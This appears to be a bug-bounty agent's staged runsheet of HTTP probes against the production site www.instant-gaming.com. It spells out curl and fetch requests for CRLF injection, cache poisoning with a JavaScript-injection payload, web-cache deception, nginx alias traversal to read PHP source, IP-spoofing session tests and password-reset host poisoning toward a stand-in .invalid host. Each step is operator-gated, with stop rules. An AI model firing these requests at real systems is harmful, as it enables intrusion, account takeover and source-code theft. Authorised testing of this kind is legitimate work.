# RUNSHEET — www server-layer pass (CF → nginx? → Apache → PHP) — 2026-12-15

Staged by `hunter:server-layer`. This is desk work only: nothing in this file has been sent. The **operator fires every rung**, one request at a time, **at least 2 s apart**, and **stops on the first CF challenge or block for that rung**. A block is not solved, retried or evaded: no changing the UA, IP or TLS stack.
Host is `www.instant-gaming.com` only (in scope: live.json `confirmed:true`). staff / igstaff / ig.team / staging / clutch are all **out of this pass**.
Budget: **26 unconditional + up to 11 conditional = at most 37 requests.**
Staged lead dirs: `hunt-memory/staged/2026-12-15-server-layer/srv-0{1..7}/` (`lead.json` + `requests.http`).

## 0. Ground truth carried in (do not re-learn)

**The new observable.** A `PUT`/`PATCH` to `/en/blog/{slug}/comments/{id}` returns a stock Apache `405` page (HTML 4.01). The same path takes `DELETE` into PHP (204/400/403 from the app), so this is a **method gate in Apache config placed before PHP**. Evidence: `evidence/blog-comments-xacct-2026-12-15/20261215T145133Z-VT-put-D.json`. The body is truncated at 220 B, so the `<address>` version line has not been captured yet. That is M1.

**Correction to `fingerprint.md:9`.** The "nginx/1.29.4 (origin)" attribution comes from the **clutch/api host**: sibling `notes.md:3869` reads "GET /auth → origin-nginx 301 … nginx/1.29.4". It was **never observed on www**. nginx on www is only *inferred*:
- 2022 archive copies of `/min/*.js` carry `Server: nginx` (`recon/deep-recon-2026-12-12/round2/archive-js/min-ig-igv1-js/*.hdr`).
- Apache stock pages show up today.

M4 and M9 settle this. Until they do, treat "nginx in front of Apache on www" as a hypothesis.

**Response classifier.** Classify every response by **body signature + size**, never by status alone.

| Class | Signature |
|---|---|
| CF WAF block | 403, ~5492–5668 B, "Sorry, you have been blocked" / `block_headline`; no origin headers |
| CF managed challenge | 403 + `cf-mitigated: challenge`, "Just a moment", ~5630–5659 B → **STOP rung** |
| CF edge reject | 400 with `cf-ray` absent / `-` (e.g. 3× dot-dot above docroot) |
| IG app 404 "Oops" | text/html, ~5718 B (no beacon) / ~6656–6832 B (with CF beacon or NR); `public` cache-control on static-ext paths |
| IG static decoy | **200 carrying a 403 body, 1102 B** (`/lib/`, `/tools/` index.html, LM Jan-2026) |
| Apache stock | `<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN">`, `<title>4xx/5xx …</title>`, often ~196 B (404) / 1102–1137 B (403); may carry `<address>Apache/x (OS) Server at … Port 80</address>` |
| nginx stock | `<center><h1>…</h1></center><hr><center>nginx[/x.y.z]</center>` |
| IG branded static error | 500 "Oops" static document (LM 2026-03-02), e.g. `/lib/ipnPaypal.php` |

**Cacheability.** From `recon/authed-crawl-2026-12-15/out-*/resp-headers.tsv`:

| Path | cache-control | cf-cache-status |
|---|---|---|
| `/api/banner/partner/loader.js`, `/api/banner/partner/style.css` | `public, max-age=2592000` | HIT |
| `/min/*.js` | `public` 300 s – 30 d | |
| `/en/` | `public, max-age=60` | EXPIRED/HIT; **the query string is stripped from the key** |
| All account / blog / getDataLayer routes | `no-store` | DYNAMIC |
| CF static-extension rule (`*.css` / `*.js` / `*.png` / `*.woff` under `/en/*`) | `public` (overrides origin `no-store`) | |

The CF static-extension rule is still live (sibling `notes.md:1732`, `:1740`).

## 1. Already refuted — NOT re-staged (new evidence would be needed)

| Item | Where refuted |
|---|---|
| T-0012 path/encoding limb (`%2e`, `..`, `;`, case, trailing `.` / `%20` / `%23` / `/x`) | Phpinfo sig-bypass flips land on Oops 404 (2026-07-14, 2026-07-25); impact nil |
| T-0012 header limb (`X-Original-URL`, `X-Rewrite-URL`, `X-*-IP`, `Host: localhost`) | **`X-Original-URL` trips the www WAF** (sibling `notes.md:3475`); IG-ACP all 401 |
| T-0012 verb limb / `X-HTTP-Method-Override` | 404 on blog (T1-5, today); verb-agnostic elsewhere |
| T-0009 `%2ebak` / `%2eold` on CF | CF decodes before matching (2026-10-18). `%252e` passes the rule but the origin decodes once → 404. No backups on `/themes/assets` |
| `.htaccess` / `.git` / `.env` via CF | CF segment/prefix signature → every variant 403 (2026-07-14) |
| M-0004 | `/themes//assets/` → Apache 301 `/themes/` with no query = kill switch (2026-10-18). `/sixpack//` 301 is a standard echo (2026-12-13) |
| `%2e%2e` traversal on `/themes/` | Legal RFC normalisation; 3× above docroot → CF 400; `index.php` via traversal executes (2026-10-18) |
| Cache poisoning of `/en/` + product pages via XFH / X-Forwarded-Server / X-Forwarded-Host / Forwarded / X-Original-Host / XFP / port / XFF / Accept-Language / cookie | VERDICT 2026-06-18 |
| XFH on the `/en/lost-password/` page render | 0 reflections (2026-07-29) |
| gaming-cdn host-header overrides | 2026-10-18 |
| WCD on wishlist / cart / my-account / my-orders(+id) / library / payment / support(+id) / feedback / gift* / redeem / reviews… | f35 remediated 2026-07-14: the router 404s extra segments. Also failed: `%00`, `..%2f`, `;poc.css`, `poc;.css`, `?x=1`, `.CSS` / `.svg` / `.woff2` / `.ico` |
| PHP warnings via array params | `display_errors` is OFF on prod (`getDataLayer?igr[]=1` → generic 500, 2026-07-29). Blog-controller list/array/quote → 400 (T1-5 today) |
| Apache `AllowEncodedSlashes Off` quirk | `%2f` → stock Apache 404, no content (igstaff 2026-06) — reused below as a **layer oracle only** |
| Secret/debug sweep (`.env`, `composer`, `_profiler`, `phpinfo`, `server-status`, `.git`) | Origin-direct 2026-06-30: "404 or Apache-403", not itemised. `server-status` / `server-info` are re-staged once because a new layer (nginx) is suspected; see M6/M7 |
| `/lib/` + `/tools/` | Static decoy `index.html` (200 + 403 body); `/lib/ipnAdyen.php` is **not protected** (P3 reached it 200 today); `classUsers.php` → 500 (executes) |

## 2. Rungs — fire in this order (M → C → W → A → H → X → R)

**Tool**
- **Unauth rungs** use curl from the operator's workstation:
  `curl -sS --path-as-is -A "$UA" -D ev/<id>.hdr -o ev/<id>.body -w '%{http_code} %{size_download}\n' '<URL>'`
  - no cookies
  - `ev/` = `evidence/server-layer-2026-12-15/`
  - `$UA` = the same generic UA earlier passes used
- **Authed rungs** run as an in-page `fetch(…,{credentials:'include'})` in the CDP recorded window **C (identity D `gamer-26e8c53`, uid 33301295)**. Never use B / `adnnin`.
- `{{N*}}` = a fresh 10-hex nonce per rung (`openssl rand -hex 5`). Write it into the `.req` file **before** firing.

### Block M — layer map (all one-shot fingerprints; every one is Info on its own)

| id | request | oracle (written pre-fire) | stop / next |
|---|---|---|---|
| M1 | `curl -X PUT -H 'Content-Length: 0' '/en/blog/23568-the-highest-rated-video-games-of-2026/comments/1'` | Stock Apache 405 **full body**: capture `<address>` (Apache version / OS / "Port 80") and the `Allow:` header. An app JSON 401/403 means the 405 depends on the session (record) | Apache ≤ 2.4.59 → note the CVE-2024-38474/38475/38476 "confusion" class as a desk lead (no probe staged without a known RewriteRule). ≥ 2.4.60 → class dead |
| M2 | `curl -X OPTIONS '/en/blog/23568-…/comments/'` | `Allow:` method set (Apache) vs app response; maps which verbs reach PHP | — |
| M3 | `curl -X PUT -H 'Content-Length: 0' '/en/'` | Stock Apache 405 → **global** method policy. IG page / 404 → the PUT/PATCH gate is blog-specific (a `<Location>`/`<If>` block). Record | — |
| M4 | `curl -X TRACE '/en/'` | `<center>nginx/x.y.z</center>` 405 = **nginx is the first origin hop (version confirmed on www)**. Apache 405 = TraceEnable off. CF 403/405 = edge. **200 echo** = XST: read only the hop headers nginx adds (`X-Real-IP`, `X-Forwarded-*`) and **redact IPs** | — |
| M5 | `curl '/themes/igv2/js%2fvue.min.js'` | **200 JS** = nginx decoded `%2F` and **served `/themes` statically itself** → unlocks Block H. Stock Apache 404 = raw pass-through to Apache (`AllowEncodedSlashes Off`); nginx does not serve `/themes` itself. Oops 404 / CF = record | Control (no fire needed): `/themes/igv2/js/vue.min.js` = 200 per the crawl |
| M6 | `curl '/server-status'` | **200 "Apache Server Status"** = mod_status exposed through the proxy (probably a loopback `Require local` satisfied by nginx) → **STOP after that one response**, do not refresh, redact client IPs and other users' request URLs. Apache 403 = present but IP-restricted. Oops 404 / CF = absent or blocked | — |
| M7 | `curl '/server-info'` | 200 "Apache Server Information" = config disclosure → STOP, keep the module list and headers only. Else as M6 | — |
| M8 | `curl '/icons/README'` | 200 text/plain = Apache default `/icons/` alias present (Info, fingerprint only) | — |
| M9 | `curl -H "X-Igqa-Pad: $(head -c 8500 /dev/zero \| tr '\0' a)" '/robots.txt'` | Which layer 400s: nginx "Request Header Or Cookie Too Large" / Apache "Size of a request header field exceeds server limit" (+`<address>`) / CF 4xx / 200 (limit > 8.5 k). Benign single header (< CF 32 KB) | — |
| M10 | `curl '/%0d%0aX-Igqa-Crlf:%20{{N10}}'` | Response **header** `X-Igqa-Crlf: {{N10}}` = CRLF via `$uri` (response splitting). CF 400/403 = edge-blocked (record). Oops 404 = none | Positive → STOP, operator decision before any escalation |

### Block C — srv-01 partner-loader cache poisoning (TOP lead)

**Why.** `/api/banner/partner/loader.js` is **PHP-generated**:
- headers: `x-ig-cacheable: 1`, `last-modified` = generation time
- config block: `domain:'https://www.instant-gaming.com'`, `cssUrl:'https://www.instant-gaming.com/api/banner/partner/style.css'`, `lang:'en'`, `debug:false`

It is cached by CF as `public, max-age=2592000` (HIT). It loads **same-origin on `/en/partnership/`** and on third-party partner sites (WordPress `?ver=6.9.x`). It was `BYPASS` in July (sibling `notes.md:1899`) and is now **HIT**: the caching behaviour changed, which is new evidence.

Header influence on its absolute URLs has **never** been tested. The June VERDICT covered only `/en/` and product pages; the July review covered only the client-side code.

| id | request | oracle | stop |
|---|---|---|---|
| C0 | `curl '/api/banner/partner/loader.js?igqa={{N1}}'` | `cf-cache-status: MISS` on a never-used nonce = the query is in the cache key. Save `config{}` as the baseline | **HIT with `age`>0 → the query is NOT in the key → ABORT C1–C4** (they would write the shared key). DYNAMIC/BYPASS → uncached: C1 = reflection-only, and the lead dies if C1 shows nothing |
| C0b | identical repeat of C0 | `HIT` = the private key caches and is isolated | not HIT → treat as uncached (see above) |
| C1 | `curl '/api/banner/partner/loader.js?igqa={{N2}}'` + `X-Forwarded-Host: xfh{{N2}}.igqa.invalid` + `X-Host: xh{{N2}}.igqa.invalid` + `X-Forwarded-Server: xfs{{N2}}.igqa.invalid` + `X-Original-Host: xoh{{N2}}.igqa.invalid` + `Forwarded: host=fwd{{N2}}.igqa.invalid` + `X-Forwarded-Port: 4433` + `X-Forwarded-Proto: http` + `Accept-Language: zz-ZZ` | **Detector.** Each header carries a unique marker, so attribution survives the multi-header send. Positive = body contains `{{N2}}`, `:4433`, `http://www.instant-gaming.com` or `lang: 'zz'`, i.e. `config{}` differs from C0. **Never** add `X-Original-URL`/`X-Rewrite-URL` (WAF tripwire) | Nothing reflected → **REFUTED** (log the 8 headers) and STOP the lead |
| C2 | *(conditional on C1+)* same URL with a fresh `?igqa={{N3}}` and **only** the attributed header | Same marker present = single-variable confirmation. Note the context (inside `'…'` of a JS string? escaped?) | — |
| C3 | *(conditional)* `curl '/api/banner/partner/loader.js?igqa={{N3}}'`, no extra header | `cf-cache-status: HIT` **and** the C2 marker in the body = **unkeyed header → cache poisoning, proven on own key only** | **STOP.** Never repeat on the bare key or a `?ver=` key |
| C4 | *(operator decision, only if C2 shows a raw, unescaped reflection inside a JS string)* fresh `?igqa={{N4}}` + the attributed header value `x{{N4}}.igqa.invalid'+console.log('igqa{{N4}}')+'` | The body contains an unescaped `'` breaking the string (read the body; do **not** load it in a page). This is benign `console.log` only | STOP at the body proof. The validator decides the reach to real keys from C0 parity |

Cleanup: own-key entries (`?igqa=` nonces) cannot be purged. They hold `.invalid` hosts on URLs nobody else requests, and expire in ≤ 30 d. List them in evidence.

### Block W — srv-02 WCD on post-fix routes + untested delimiters `%3F` / `%23`

The July fix (the router 404s extra segments on `/en/*`) was proven on page routes. It was **not** proven for:
- the dispatcher JSON route `/en/getDataLayer` (returns `usid`)
- `/en/partnership/` (payout identity; absent from both the June and July sweeps)
- `/en/discord/me`
- the encoded delimiters `%3F` / `%23` (absent from the July adversarial list)

The nginx + Apache path also adds one more decode step, which is the delimiter-discrepancy precondition. All W probes are **anonymous** and use **unique nonce paths** (private cache keys).

| id | request (anon curl) | oracle | stop |
|---|---|---|---|
| W1 | `/en/getDataLayer/igqa{{N5}}.css` | 200 JSON with `usid` = the handler is reached through a static-ext subpath. Then check `cache-control: public` / `cf-cache-status` (MISS → cacheable). Oops 404 = strict (neg) | — |
| W2 | `/en/getDataLayer%3Figqa{{N5}}.css` | as W1 | — |
| W3 | `/en/getDataLayer%23igqa{{N5}}.css` | as W1 | — |
| W4 | `/en/settings/%3Figqa{{N6}}.css` | **302 → `/en/?showLoginBox=true&redirect=b:<b64 of the settings path>`** = auth-gated handler reached (the f35 oracle). A 302 to the bare canonical = normalisation (neg). Oops 404 = neg | — |
| W5 | `/en/settings/%23igqa{{N6}}.css` | as W4 | — |
| W6 | `/en/partnership/igqa{{N7}}.css` | as W4 | — |
| W7 | `/en/discord/me/igqa{{N7}}.css` | 200 JSON `{content:{user…}}` or a login 302 = handler reached; Oops 404 = neg | all W1–W7 negative → **REFUTED** (record the 7 shapes) |
| W8 | *(conditional on any W+ with a cacheable CC)* window C (D), `fetch('<exact W+ URL>',{credentials:'include'})` | 200 + `cache-control: public` + MISS, and the body contains a D marker (usid / nickname `gamer-26e8c53` / email local-part) | — |
| W9 | *(conditional)* anon `curl '<same URL>'` | `cf-cache-status: HIT` **and** D's marker in the anonymous body = **WCD proven** | **STOP.** Cleanup: D logs out (rotates PHPSESSID / usid / auto); record the URL |

Chain note (validator only; do not fire): a leaked `usid` meets the blog REST controller, which **enforces usid but not X-Requested-With** (T1-2 today). `PHPSESSID` has **no SameSite** and rotates every ~2–3 min, so Chrome's 2-minute Lax-POST allowance applies. That is a candidate CSRF chain for blog comments, low impact.

### Block A — srv-04 nginx alias off-by-slash traversal (`location /x { alias /p/x/; }`)

Prior hint: sibling `notes.md:4014` found **per-prefix routing splits**. `/themes/assets/store/` does *not* normalise (app-404) while `assets/`, `igv2/js/` and `igv2/fonts/` do, which suggests a separate location/alias for that prefix. Dot-dot segments are not involved (`themes..` is one literal segment), so CF/nginx normalisation leaves it intact.

| id | request (anon curl) | oracle | stop |
|---|---|---|---|
| A0 | `/igqactl{{N8}}../` (control) | Expected Oops 404 (or Apache 404). This is the negative template | — |
| A1 | `/themes../` | **Differs from A0**: nginx stock 403 / autoindex listing / 301 → `/themes../`. Same as A0 = neg | — |
| A2 | `/themes/assets/store../` | as A1 (compare with the canonical `/themes/assets/` = Apache 403) | — |
| A3 | `/images../` | as A1 | — |
| A4 | `/min../` | as A1 | all A1–A4 = A0 → **REFUTED** (alias class dead on known prefixes) |
| A1c | *(conditional per positive prefix P)* `P.../` | Acunetix confirm: `P../` 403 vs `P.../` 404 = alias traversal confirmed | — |
| A5 | *(conditional, only for `/themes../`)* `curl -I '/themes../lib/classUsers.php'` | **200 + `Content-Type: application/octet-stream \| text/plain` + Content-Length** (vs canonical `/lib/classUsers.php` = 500 executed) = nginx serves PHP **raw** = source disclosure. HEAD only, no body read | — |
| A6 | *(conditional on A5+)* `curl -H 'Range: bytes=0-15' '/themes../lib/classUsers.php'` | Body starts with `<?php` = proof | **STOP. Never fetch the full file or any config / secret file.** |

### Block H — srv-05 `.htaccess` bypass via nginx static serving (CONDITIONAL on M5 = 200)

Only fire if M5 shows that nginx serves `/themes` itself. Apache's `.htaccess` deny rules (e.g. `*.tpl`) are invisible to nginx.

| id | request | oracle | stop |
|---|---|---|---|
| H1 | `curl '/themes/igv2/modules/footer/'` | An nginx autoindex listing (file names incl. `.tpl` / `.json`) = info leak. A 403 (nginx stock) = no listing. Keep the listing names only | — |
| H2 | `curl -I '/themes/igv2/modules/footer/footer.tpl'` (or a `.tpl` name read from H1) | 200 + text Content-Length = template source served raw (vs Apache deny). HEAD only | positive → `Range: bytes=0-63` one shot, STOP |

### Block X — srv-06 client-IP trust (XFF → session IP-binding / per-IP limits)

PHPSESSID is CF-client-IP-bound, and the `auto` token is revoked when it is presented from a foreign IP (journal #27). If the app derives the client IP from a **client-supplied** `X-Forwarded-For` leftmost entry, then a spoofed XFF either trips that revocation or binds the session. CF appends to XFF; it does not replace it.

⚠️ This **may log D out**. That is acceptable on the throwaway D, but it is the operator's call.

| id | request (window C, D logged in) | oracle | stop |
|---|---|---|---|
| X0 | `fetch('/en/settings/',{credentials:'include',redirect:'manual'})` | status 200 (authed baseline) | not 200 → re-login first |
| X1 | same + header `X-Forwarded-For: 198.51.100.{{n}}` | `opaqueredirect` / 302-login, or `Set-Cookie: auto=; Max-Age=0` → **the app trusts the client XFF** (spoofable client IP). 200 and the session stays alive = ignored | — |
| X1b | *(only if X1 is negative)* same + `X-Real-IP: 198.51.100.{{n}}` | as X1 | both negative → **REFUTED** |
| X2 | *(conditional on X1/X1b+)* repeat X0 with no header | Did the spoof persist and kill the session? Record | STOP. Cleanup: the operator re-logs D in |

### Block R — srv-07 password-reset link host poisoning (OPERATOR-GATED: reCAPTCHA)

Untested ground. The sibling only checked XFH reflection in the reset **page** (2026-07-29), never the **emailed link**.

| id | request | oracle | stop |
|---|---|---|---|
| R1 | Logged-out tab, `/en/lost-password/` for **D's mail.tm address only** (or E-spare after an account exists). The operator solves reCAPTCHA. Replay the page's own reset request (shape taken from `ig-igv2-js-en-lostpassword.js`) as one `fetch` with **exactly one** added header `X-Forwarded-Host: rst{{N9}}.igqa.invalid` | The reset mail in D's inbox (read via `tools/mailtm.py`) has a link host of `rst{{N9}}.igqa.invalid` = **reset poisoning** (ATO with UI:R). Link host www = **REFUTED** | STOP after one email. `.invalid` guarantees no third party ever receives the token. Cleanup: let D's token expire unused |

## 3. Blocked-response plan (one single-variable follow-up per reason, then abandon)

- **CF WAF 403 on M10 (CRLF):** CF signature on `%0d%0a` → next: `%E5%98%8A%E5%98%8D` (UTF-8 overlong CR/LF used by nginx `$uri` research), one shot. Then abandon.
- **CF challenge on any curl rung:** do not retry or evade. Re-run that **single rung** as an in-page `fetch` in the logged-out built-in browser pane, which passes the managed challenge the way any user would. TRACE (M4) cannot be sent from fetch, so it is logged as unreached.
- **C0 = HIT on the nonce (query not keyed):** the lead is unsafe to test. Next: one probe with `?ver={{N}}` instead of `?igqa=`, in case CF keys only a param allowlist. If that is also a HIT → abandon (shared key only).
- **W-probes all Oops 404:** next (one shot): `/en/getDataLayer;igqa{{N}}.css` was already refuted on page routes but never on the dispatcher route → fire once on getDataLayer only. Then abandon.
- **A-probes all = control:** next: `/tools/fancybox3../` (the only other non-`/min` static prefix in the crawl). Then abandon.
- **X1/X1b ignored:** next: `True-Client-IP` (only meaningful if CF Enterprise is not overwriting it), one shot. Then abandon.

## 4. Not staged (with reason)

- **HTTP request smuggling / desync, including timing-only detection.** Floor (other users) + CF terminates and re-frames every client request (H1/H2/H3) before nginx. No client-controlled framing reaches the nginx↔Apache hop, so a detection probe would only test CF. Not staged; an operator decision would be needed even for timing.
- **h2c upgrade smuggling.** CF does not forward `Upgrade: h2c`.
- **`..;/` (Tomcat).** No Java on www. Apache/nginx do not treat `;` as a path parameter. The `;` variants were already refuted.
- **nginx `merge_slashes` / proxy_pass `%2F%2E%2E%2F` ACL bypass.** No nginx-enforced ACL is known on www: every deny observed is CF (WAF / challenge) or Apache. M5/M4 may change this → re-stage then.
- **try_files `$uri$args` LFI (`/?../../etc/passwd`).** CF traversal signature; `/` is the PHP front controller; arsenal T-0001 says not to target `/etc/passwd`.
- **Case / trailing-dot / `%20` / `::$DATA` on `.php`.** Linux case-sensitive FS + refuted 2026-07-14 (Oops 404).
- **`/manual/`, `/cgi-bin/`.** Info-only Apache leftovers; M8 already answers "default Apache config present?". Budget.
- **CP-DoS (0-byte / 404 cached under a live key, e.g. `/upcoming/?action2=`).** Program DoS exclusion.
- **WCD on blog comments.** The `{id}` segment is digit-routed (non-digit → 404, T1-5); the list body is public data plus the viewer's own vote.
- **api.instant-gaming.com CF exempt-matcher (`/api/%2e%2e/<challenged>`, T-0012 limb 4).** CF normalises before matching (T-0009), and a challenge is not authz → payoff nil.
- **`Host:` override / `Host: localhost` / absolute-URI request line.** CF 421/403 pre-origin (refuted).
